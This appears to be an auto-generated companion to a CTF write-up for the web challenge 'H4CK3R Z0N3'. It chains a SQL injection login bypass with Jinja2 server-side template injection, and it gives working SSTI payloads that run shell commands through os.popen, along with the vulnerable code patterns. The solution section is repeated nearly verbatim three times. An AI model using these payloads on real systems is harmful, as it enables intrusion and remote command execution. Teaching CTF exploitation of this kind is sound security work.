# H4CK3R Z0N3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1AD8D1EC14834839`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: web/h4ck3r-zone/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/h4ck3r-zone/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

A web challenge with SQL injection vulnerabilities.

## Concept

A web challenge with SQL injection vulnerabilities.

## Objective

Reproduce the documented solution for H4CK3R Z0N3 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)
- 2. Server-Side Template Injection (SSTI) — Flag Read

## Tools

python

## Phases

### exploitation: Solution

Vulnerability chain: SQL Injection → SSTI (Server-Side Template Injection) Steps: 1. Bypass authentication with SQL injection: ' OR 1=1 -- 2. Find SSTI injection point in the application 3. Use SSTI payload to execute server-side code and read the flag Vulnerable code: Exploit payload: Resulting query:

```python
# Vulnerable login query:
sql = f"SELECT * FROM users WHERE username = '{username}' AND password = <REDACTED_SECRET>'"
```

**Expected:** Username:  admin' --
Password:  <REDACTED_SECRET>

### exploitation: Solution (command 2)

Vulnerability chain: SQL Injection → SSTI (Server-Side Template Injection) Steps: 1. Bypass authentication with SQL injection: ' OR 1=1 -- 2. Find SSTI injection point in the application 3. Use SSTI payload to execute server-side code and read the flag Vulnerable code: Exploit payload: Resulting query:

```python
sql = f"SELECT * FROM users WHERE username = '{username}' AND password = <REDACTED_SECRET>'"
```

**Expected:** Username:  admin' --
Password:  <REDACTED_SECRET>

### exploitation: Solution (command 3)

Vulnerability chain: SQL Injection → SSTI (Server-Side Template Injection) Steps: 1. Bypass authentication with SQL injection: ' OR 1=1 -- 2. Find SSTI injection point in the application 3. Use SSTI payload to execute server-side code and read the flag Vulnerable code: Exploit payload: Resulting query:

Documented artifact:
SELECT * FROM users WHERE username = 'admin' --' AND password = <REDACTED_SECRET>'

**Expected:** Username:  admin' --
Password:  <REDACTED_SECRET>

### flag_recovery: 2. Server-Side Template Injection (SSTI) — Flag Read

Location: app.py → report() route Vulnerable code: Step 1 — Verify SSTI: Step 2 — Read flag.txt: Alternative payloads:

```python
output = render_template_string(prev_query)   # raw user input!
```

**Expected:** {{7*7}}
...
{{config.__class__.__init__.__globals__['os'].popen('cat flag.txt').read()}}
...
{{request.application.__globals__.__builtins__.__import__('os').popen('cat flag.txt').read()}}
...
{%for c in [].__class__.__base__.__subclasses__()%}{%if c.__name__=='catch_warnings'%}{{c()._module.__builtins__['__import__']('os').popen('cat flag.txt').read()}}{%endif%}{%endfor%}

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `web/h4ck3r-zone/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/h4ck3r-zone/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
